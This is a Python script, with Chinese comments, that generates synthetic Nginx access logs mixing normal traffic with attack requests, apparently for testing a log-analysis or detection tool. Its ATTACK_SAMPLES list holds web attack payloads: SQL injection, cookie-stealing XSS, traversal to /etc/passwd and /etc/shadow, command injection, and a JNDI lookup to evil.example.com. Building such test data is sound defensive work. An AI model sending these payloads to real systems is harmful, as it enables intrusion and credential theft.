#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
示例 combined 访问日志生成器。

用法:
    python3 gen_sample_log.py 1000000 /tmp/attack-1m.log

生成包含正常业务流量与混合攻击特征(可选)的 Nginx combined 格式日志,
用于本地演示与百万级性能测试。
"""
import random
import sys
import datetime

WEIGHTS_NORMAL = [(200, 86), (301, 2), (304, 4), (400, 1), (403, 2), (404, 4), (500, 1)]

PATHS = [
    "/", "/index.html", "/login", "/api/user/info", "/api/order/list",
    "/static/js/app.js", "/static/css/app.css", "/static/img/logo.png",
    "/api/search?q=keyword", "/api/product/123", "/api/cart/add",
    "/admin/dashboard", "/api/report/export", "/favicon.ico",
    "/api/upload", "/news/list?page=2", "/api/comment/submit",
]

ATTACK_SAMPLES = [
    '/api/user?id=1%20UNION%20SELECT%20password%20FROM%20users--',
    '/search?q=%27%2C%20OR%201%3D1--',
    '/api/login?user=admin%27%20AND%20SLEEP(5)--&pass=x',
    '/item/show?id=1%22%3E%3Cscript%3Ealert(document.cookie)%3C/script%3E',
    '/comment?content=%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E',
    '/download?file=../../../../etc/passwd',
    '/download?file=%2e%2e%2f%2e%2e%2fetc%2fshadow',
    '/exec?cmd=%3Bcat%20/etc/passwd',
    '/api/import?tpl=${jndi:ldap://evil.example.com/a}',
    '/shell.php?cmd=eval($_POST[1])',
    '/.git/config',
    '/.env',
    '/phpmyadmin/index.php',
    '/manager/html',
    '/wp-login.php',
]

BROWSER_UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Safari/605.1.15",
    "Mozilla/5.0 (Linux; Android 13; Pixel 7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.1 Mobile/15E148 Safari/604.1",
]
SCANNER_UA = [
    "sqlmap/1.7#stable (http://sqlmap.org)",
    "Nikto/2.5.0",
    "Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)",
    "Mozilla/5.0 (compatible; AWVS 15)", 
    "Go-http-client/2.0",
]

REFERERS = [
    "https://www.example.com/", "https://www.example.com/news",
    "https://cn.bing.com/search?q=example", "-", "-", "-", "-",
]

MONTHS = ["Jan", "Feb", "Mar", "Apr", "May", "Jun", "Jul", "Aug", "Sep", "Oct", "Nov", "Dec"]


def rand_ip(rng, attacker=False):
    if attacker:
        return rng.choice([
            "45.83.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250)),
            "103.97.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250)),
            "185.220.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250)),
            "91.240.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250)),
        ])
    r = rng.random()
    if r < 0.55:
        return "112.10.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250))
    if r < 0.8:
        return "223.104.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250))
    return "119.123.%d.%d" % (rng.randint(1, 250), rng.randint(1, 250))


def main():
    total = int(sys.argv[1]) if len(sys.argv) > 1 else 100000
    out = sys.argv[2] if len(sys.argv) > 2 else "sample-access.log"
    rng = random.Random(2024)

    base = datetime.datetime(2025, 6, 20, 8, 0, 0)
    span_sec = 3 * 86400

    with open(out, "w", encoding="utf-8") as f:
        for i in range(total):
            ts = base + datetime.timedelta(seconds=rng.uniform(0, span_sec))
            is_attack = rng.random() < 0.03
            if is_attack:
                ip = rand_ip(rng, attacker=True)
                path = rng.choice(ATTACK_SAMPLES)
                ua = rng.choice(SCANNER_UA)
                status = rng.choice([200, 200, 403, 404, 500])
                method = "GET" if rng.random() < 0.85 else "POST"
            else:
                ip = rand_ip(rng)
                path = rng.choice(PATHS)
                ua = rng.choice(BROWSER_UA)
                status = rng.choices([w[0] for w in WEIGHTS_NORMAL],
                                     weights=[w[1] for w in WEIGHTS_NORMAL])[0]
                method = "POST" if (path.startswith("/api/") and rng.random() < 0.45) else \
                    ("HEAD" if rng.random() < 0.02 else "GET")
            ref = rng.choice(REFERERS)
            size = rng.randint(300, 60000) if status == 200 else rng.randint(100, 900)
            rt = round(rng.uniform(0.001, 0.4) + (5 if "SLEEP" in path else 0), 3)
            tz = "+0800"
            f.write(
                '%s - - [%02d/%s/%04d:%02d:%02d:%02d %s] "%s %s HTTP/1.1" %d %d "%s" "%s" %.3f\n'
                % (ip, ts.day, MONTHS[ts.month - 1], ts.year, ts.hour, ts.minute,
                   ts.second, tz, method, path, status, size, ref, ua, rt)
            )
            if i % 100000 == 0 and i:
                print("generated", i)
    print("done:", out, "lines:", total)


if __name__ == "__main__":
    main()
